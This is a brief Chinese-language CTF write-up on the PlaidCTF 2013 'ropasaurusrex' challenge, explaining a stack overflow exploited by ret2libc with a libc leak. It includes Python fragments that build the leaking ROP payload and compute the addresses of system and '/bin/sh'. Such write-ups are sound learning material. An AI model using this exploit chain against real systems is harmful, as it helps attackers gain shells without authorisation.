# 漏洞分析报告: ropasaurusrex

## 基本信息
- CTF: PlaidCTF 2013
- 架构: i386
- 类型: ret2libc with leak

## 漏洞分析
- 栈溢出漏洞
- 需要泄漏libc地址
- 没有system和/bin/sh的直接地址

## 利用步骤

### Stage 1: 泄漏libc
```python
payload = flat([
    'A'*140,
    write_plt,
    pop3_ret,
    1, read_got, 4,
    main_addr
])
```

### Stage 2: 计算并利用
```python
libc_base = leaked - libc.symbols['read']
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))
```

## 难度: 中级